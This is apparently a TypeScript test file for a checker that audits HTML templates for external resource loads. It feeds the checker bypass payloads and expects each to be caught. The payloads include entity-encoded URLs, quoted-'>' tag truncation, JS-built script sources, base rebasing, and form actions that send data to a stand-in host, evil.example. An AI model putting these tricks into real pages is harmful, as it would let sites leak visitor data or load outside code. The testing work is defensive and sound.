/**
 * Pinning proof for the step11 template checker (R2-P2-S28-M1/L1).
 *
 * The checker used to flag local sibling assets (./shop.js) as external,
 * scan only the index page of multi-file templates, double-count the
 * shop index length, and miss whole external-load vectors (CSS url(),
 * @import, iframe/video/source, og:image, dynamic import, .src = 'https…',
 * case variants). These synthetic templates pin the fixed behaviour,
 * including that the gallery Unsplash allowlist is narrow: images only,
 * that host only, that template only.
 */
import assert from 'node:assert/strict';
import { auditTemplate, parseCliArgs } from './verify-templates-step11.ts';

type Tpl = { id: string; html: string; files?: Array<{ path: string; html: string }> };

const pad = 'x'.repeat(2100);
function page(body: string, extraHead = ''): string {
  return `<!DOCTYPE html>\n<html lang="bn">\n<head>\n<title>t</title>${extraHead}</head>\n<body>${body}<!-- ${pad} --></body>\n</html>`;
}
function failures(t: Tpl): string[] {
  return auditTemplate(t).filter((c) => !c.ok).map((c) => c.label);
}
function expectClean(t: Tpl, why: string) {
  assert.deepEqual(failures(t), [], `${why}: expected no failures, got ${failures(t).join('; ')}`);
}
function expectFail(t: Tpl, needle: string, why: string) {
  const f = failures(t);
  assert.ok(
    f.some((label) => label.includes(needle)),
    `${why}: expected a failure containing ${JSON.stringify(needle)}, got [${f.join('; ')}]`,
  );
}

// 1. Clean single-file template passes everything.
expectClean({ id: 'clean', html: page('<p>hi</p>') }, 'clean single-file');

// 2. External <script src> spelling variants all fail (L1).
for (const tag of [
  '<script  src="https://evil.example/x.js"></script>',
  '<script src = "https://evil.example/x.js"></script>',
  '<script async src="https://evil.example/x.js"></script>',
  '<SCRIPT SRC="https://evil.example/x.js"></SCRIPT>',
  '<script\nsrc="//evil.example/x.js"></script>',
  "<script src='https://evil.example/x.js'></script>",
]) {
  expectFail({ id: 's', html: page(tag) }, 'external <script> src', `script variant ${tag}`);
}

// 3. A single-file template may not reference even a local script/stylesheet:
//    standalone means inline only.
expectFail(
  { id: 's', html: page('<script src="./x.js"></script>') },
  'sibling',
  'single-file local script src',
);
expectFail(
  { id: 's', html: page('<p>x</p>', '<link rel="stylesheet" href="./x.css">') },
  'sibling',
  'single-file local stylesheet',
);

// 4. Multi-file: existing sibling script/stylesheet/page links pass;
//    a reference to a file that is not shipped fails.
const multiIndex = `<!DOCTYPE html>\n<html><head><title>t</title><link rel="stylesheet" href="./a.css"></head><body><a href="./page.html">p</a><script src="./a.js"></script></body></html>`;
const multi: Tpl = {
  id: 'multi',
  html: multiIndex,
  files: [
    { path: 'a.js', html: `var a = "${pad}";` },
    { path: 'a.css', html: 'body{color:#000}' },
    { path: 'page.html', html: page('<p>page</p>') },
    { path: 'index.html', html: multiIndex },
  ],
};
// Short index (<2000) is fine for multi-file: content lives in siblings,
// and length is counted once, over all files (M1 double-count fix).
assert.ok(multiIndex.length < 2000, 'fixture index must be short');
expectClean(multi, 'multi-file with existing siblings');

const missingSibling: Tpl = {
  ...multi,
  html: multiIndex.replace('./a.js', './nope.js'),
  files: multi.files?.map((f) =>
    f.path === 'index.html' ? { ...f, html: multiIndex.replace('./a.js', './nope.js') } : f,
  ),
};
expectFail(missingSibling, 'sibling', 'multi-file missing sibling script');

const missingPage: Tpl = {
  ...multi,
  html: multiIndex.replace('./page.html', './gone.html'),
  files: multi.files?.map((f) =>
    f.path === 'index.html' ? { ...f, html: multiIndex.replace('./page.html', './gone.html') } : f,
  ),
};
expectFail(missingPage, 'page link', 'multi-file link to unshipped page');

// 5. External assets hiding in a sibling file are caught (M1: scan all files).
const dirtySibling: Tpl = {
  ...multi,
  files: multi.files?.map((f) =>
    f.path === 'page.html' ? { ...f, html: page('<img src="https://evil.example/x.png">') } : f,
  ),
};
expectFail(dirtySibling, 'external <img> src', 'external img in sibling page');

// 6. Gallery Unsplash allowlist is narrow (M1 policy): that template,
//    that host, <img>/srcset only.
const unsplash = 'https://images.unsplash.com/photo-1?auto=format&w=400';
expectClean(
  { id: 'gallery', html: page(`<img src="${unsplash}" srcset="${unsplash} 400w">`) },
  'gallery Unsplash img+srcset allowlisted',
);
expectFail(
  { id: 'gallery', html: page('<img src="https://evil.example/x.png">') },
  'external <img> src',
  'gallery other-host img still banned',
);
expectFail(
  { id: 'other', html: page(`<img src="${unsplash}">`) },
  'external <img> src',
  'Unsplash img outside gallery still banned',
);
expectFail(
  { id: 'gallery', html: page(`<script src="${unsplash}"></script>`) },
  'external <script> src',
  'Unsplash as script still banned',
);
expectFail(
  { id: 'gallery', html: page(`<img src="${unsplash}" srcset="${unsplash} 400w, https://evil.example/x.png 800w">`) },
  'external srcset',
  'evil srcset entry beside allowlisted one still banned',
);

// 7. Remaining external-load vectors (L1).
const vectors: Array<[string, string]> = [
  ['<style>body{background:url(https://evil.example/x.png)}</style>', 'CSS url()'],
  ['<style>@import "https://evil.example/x.css";</style>', '@import'],
  ['<iframe src="https://evil.example/embed"></iframe>', 'iframe'],
  ['<video src="https://evil.example/v.mp4"></video>', 'media src'],
  ['<video><source src="//evil.example/v.mp4"></video>', 'media src'],
  ['<audio src="https://evil.example/a.mp3"></audio>', 'media src'],
  ["<script>import('https://evil.example/x.js')</script>", 'dynamic import'],
  ["<script>var i = new Image(); i.src = 'https://evil.example/x.png';</script>", 'src assignment'],
  ['<script>FETCH("/api")</script>', 'fetch('],
  ['<script>var x = new xmlhttprequest();</script>', 'XMLHttpRequest'],
  ['<p>HTTPS://API.OPENAI.COM/v1</p>', 'api.openai.com'],
];
for (const [body, needle] of vectors) {
  expectFail({ id: 'v', html: page(body) }, needle, `vector ${body.slice(0, 50)}`);
}
expectFail(
  { id: 'v', html: page('<p>x</p>', '<meta property="og:image" content="https://evil.example/x.png">') },
  'og:image',
  'og:image external',
);
expectFail(
  { id: 'v', html: page('<p>x</p>', '<link rel="preconnect" href="https://evil.example">') },
  'external <link> href',
  'preconnect external',
);
// An external host literal in JS data (no markup vector) is still caught.
expectFail(
  { id: 'v', html: page("<script>var u = 'https://evil.example/data.json';</script>") },
  'external host',
  'external host literal in script data',
);
// User-click links stay allowed (wa.me is the templates' contact route).
expectClean(
  { id: 'v', html: page('<a href="https://wa.me/8801000000000">chat</a>') },
  'wa.me click link allowed',
);

// 8. Residual bypasses (R2-P3-S28-L1 + R2-P3-S30-L3): entity-encoded
//    URLs, a quoted '>' truncating tag extraction, JS-concatenated /
//    variable-held URLs, protocol-relative anchors, <base>, external
//    form action/formaction.
const residual: Array<[string, string, string]> = [
  // Browsers decode entities in attribute values before loading.
  ['<img src="https&#58;//evil.example/x.png">', 'external <img> src', 'entity-encoded img src'],
  ['<img src="&#104;ttps://evil.example/x.png">', 'external <img> src', 'entity-encoded scheme letter'],
  ['<img srcset="https&#58;//evil.example/x.png 400w">', 'external srcset', 'entity-encoded srcset'],
  ['<script src="https&#58;//evil.example/x.js"></script>', 'external <script> src', 'entity-encoded script src'],
  // A '>' inside a quoted attribute must not truncate the tag: an
  // allowlisted image host (or wa.me) as a script still fails.
  ['<script data-x=">" src="https://wa.me/x.js"></script>', 'external <script> src', 'quoted-> script on wa.me'],
  // JS-constructed loads: bare scheme literal concatenated with a host,
  // and a variable holding an external/allowlisted URL fed to .src.
  ["<script>var u = 'https://' + 'evil.example/x.js'; var s = document.createElement('script'); s.src = u;</script>", 'external', 'concatenated scheme+host'],
  ["<script>var u = 'https://wa.me/x.js'; var s = document.createElement('script'); s.src = u;</script>", 'external', 'variable-held wa.me URL assigned to script src'],
  ["<script>var u = '//evil.example/x.js'; import(u);</script>", 'external', 'variable dynamic import'],
  // Protocol-relative anchor to a non-allowlisted host.
  ['<a href="//evil.example/phish">x</a>', 'external', 'protocol-relative anchor'],
  ['<a href="https&#58;//evil.example/phish">x</a>', 'external', 'entity-encoded anchor'],
  // S30-L3: <base> rebases every sibling reference externally; an
  // external form action/formaction exfiltrates visitor data.
  ['<base href="//evil.example/">', 'base', 'protocol-relative base href'],
  ['<base href="./">', 'base', 'any base element banned'],
  ['<form action="//evil.example/collect"></form>', 'form action', 'protocol-relative form action'],
  ['<form action="https://evil.example/collect"></form>', 'form action', 'external form action'],
  ['<form><button formaction="https&#58;//evil.example/collect">go</button></form>', 'form action', 'entity-encoded formaction'],
];
for (const [body, needle, why] of residual) {
  expectFail({ id: 'r', html: page(body) }, needle, why);
}
// The quoted-'>' trick on the gallery host, in the gallery template
// itself (host allowlisted there, script vector is not).
expectFail(
  { id: 'gallery', html: page('<script data-x=">" src="https://images.unsplash.com/x.js"></script>') },
  'external <script> src',
  'quoted-> script on gallery host',
);
// Legit forms the stricter checks must not break: local form, fragment
// and mailto anchors, allowlisted click link, local .src from data.
expectClean(
  { id: 'r', html: page('<form onsubmit="return false"><button type="submit">go</button></form><a href="#top">top</a><a href="mailto:a@example.com">mail</a><script>var i = new Image(); i.src = window.__localSrc;</script>') },
  'local form/anchors/data src stay clean',
);

// An out-of-range numeric entity in prose must not crash the checker.
expectClean(
  { id: 'r', html: page('<p>&#999999999; &#x110000;</p>') },
  'out-of-range entities do not crash classification',
);

// 9. CLI parsing (R2-P3-S28-L3): --base=<url> must run the live flow,
//    not silently skip it; unknown flags are errors, never ignored.
assert.equal(parseCliArgs(['--base=http://localhost:3456']).base, 'http://localhost:3456', '--base= equals form parsed');
assert.equal(parseCliArgs(['--base', 'http://localhost:3456']).base, 'http://localhost:3456', '--base space form parsed');
assert.equal(parseCliArgs([]).base, '', 'no --base means static only');
assert.throws(() => parseCliArgs(['--base']), /--base needs a URL/, '--base without value throws');
assert.throws(() => parseCliArgs(['--base=']), /--base needs a URL/, '--base= empty throws');
assert.throws(() => parseCliArgs(['--bas', 'http://localhost:3456']), /unrecognised/, 'mistyped flag throws');
assert.throws(() => parseCliArgs(['--base', 'http://localhost:3456', '--extra']), /unrecognised/, 'unknown extra flag throws');

console.log('templates-checker-proof: all assertions passed');
